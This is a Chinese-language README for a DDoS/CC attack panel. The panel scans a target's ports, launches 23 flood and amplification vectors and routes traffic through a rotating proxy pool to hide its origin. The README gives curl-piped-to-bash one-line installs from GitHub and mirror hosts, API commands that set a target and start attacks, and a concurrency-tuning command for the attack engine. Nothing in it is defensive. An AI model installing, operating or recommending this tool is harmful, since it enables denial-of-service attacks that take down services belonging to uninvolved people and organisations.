# DDOS+CC 控制台

端口扫描 + 23 种攻击向量 + 代理池轮询 + 态势地图，一条命令装好。

## 一键远程安装

**官方源（GitHub）**

```bash
bash <(curl -fsSL https://raw.githubusercontent.com/shitaomuyan-cloud/DDoS-CC/main/remote-install.sh)
```

**加速渠道（国内镜像）**

```bash
bash <(curl -fsSL https://ghproxy.net/https://raw.githubusercontent.com/shitaomuyan-cloud/DDoS-CC/main/remote-install.sh)
```

备用加速：

```bash
bash <(curl -fsSL https://gh-proxy.com/https://raw.githubusercontent.com/shitaomuyan-cloud/DDoS-CC/main/remote-install.sh)
```

或：

```bash
curl -fsSL https://raw.githubusercontent.com/shitaomuyan-cloud/DDoS-CC/main/remote-install.sh | bash
```

安装完成后打开 `http://<服务器IP>:8899`。

可选环境变量：

```bash
APP_DIR=/root/ddos_cc WEB_PORT=8899 SKIP_POOL=1 \
  bash <(curl -fsSL https://raw.githubusercontent.com/shitaomuyan-cloud/DDoS-CC/main/remote-install.sh)
```

## 一键远程卸载

```bash
curl -fsSL https://raw.githubusercontent.com/shitaomuyan-cloud/DDoS-CC/main/remote-install.sh | bash -s uninstall
```

加速渠道：

```bash
curl -fsSL https://ghproxy.net/https://raw.githubusercontent.com/shitaomuyan-cloud/DDoS-CC/main/remote-install.sh | bash -s uninstall
```

卸载会停掉面板 / 攻击进程 / 代理池守护，并删除 `APP_DIR`（默认 `/root/ddos_cc`）。

## 使用

1. 浏览器打开 `http://<服务器IP>:8899`
2. 输入目标 IP / 域名
3. 点「扫描端口」：masscan 全端口 SYN 扫描 + nmap 兜底，再对每个候选端口做应用层复检（banner / TLS / HTTP 状态行），只保留真实开放端口
4. 点端口加入攻击（可多选）
5. 选攻击方式（推荐 / L4 传输层 / L7 应用层 / CC 攻击，可多选）
6. 点「启动攻击」→ 地图显示本机 + 代理 → 目标的弧线；点「暂停」停止

## 攻击方式（23 种）

- **L4 传输层（12）**：SYN / UDP / ACK / RST / FIN / PSH / NULL / XMAS / SYNA / SLOW / AMP / UFRG
- **L7 应用层（5）**：H2 / POST / HTTP / SREAD / RNG
- **CC 攻击（6）**：CC / CCP / CCS / CCU / CCJ / CCH

## 代理池

- 78 个公开源抓取 → 快速 TCP 预检 → 应用层验证 → 只保留可用代理，并与上一轮可用池合并
- 攻击时轮询整个代理池，池非空则 HTTP/CC 请求 100% 走代理
- 守护进程每 10 分钟自动刷新一次
- 面板控制台显示 `PROXY 池` 数量与 `PROXY 出口 轮询 100%`

## 文件说明

| 文件 | 说明 |
|---|---|
| `remote-install.sh` | 一键远程安装 / 卸载（唯一脚本） |
| `web/server.py` | 面板后端：扫描 / 探测 / 启停 / 地理 / 状态接口 |
| `web/static/index.html` | 控制台前端（暗色终端风 + 态势地图） |
| `web/static/world.json` | 世界地图数据 |
| `scanner.py` | 端口扫描与真实开放端口复检 |
| `attack_runner.py` | 攻击引擎（23 种向量） |
| `proxy_pool.py` | 代理池抓取与校验 |
| `pool_daemon.sh` / `pool_refresh.sh` | 代理池定时刷新守护 |
| `reflectors.txt` | AMP 反射器列表 |
| `proxy_pool.txt` / `proxy_pool.json` | 随仓库附带的代理池快照 |
| `LICENSE` | MIT |

## 常用接口

```bash
curl -s http://127.0.0.1:8899/api/status
curl -s http://127.0.0.1:8899/api/methods
curl -s -X POST http://127.0.0.1:8899/api/scan -H 'Content-Type: application/json' -d '{"host":"example.com"}'
curl -s -X POST http://127.0.0.1:8899/api/ports -H 'Content-Type: application/json' -d '{"ports":"80,443"}'
curl -s -X POST http://127.0.0.1:8899/api/methods -H 'Content-Type: application/json' -d '{"methods":["cch"]}'
curl -s http://127.0.0.1:8899/api/start
curl -s http://127.0.0.1:8899/api/stop
```

## 调参

```bash
ATK_CONC=512 python3 attack_runner.py <host> 0 <ports> <methods>   # 并发线程数（默认 256）
python3 proxy_pool.py 600                                           # 代理池校验并发（默认 600）
```
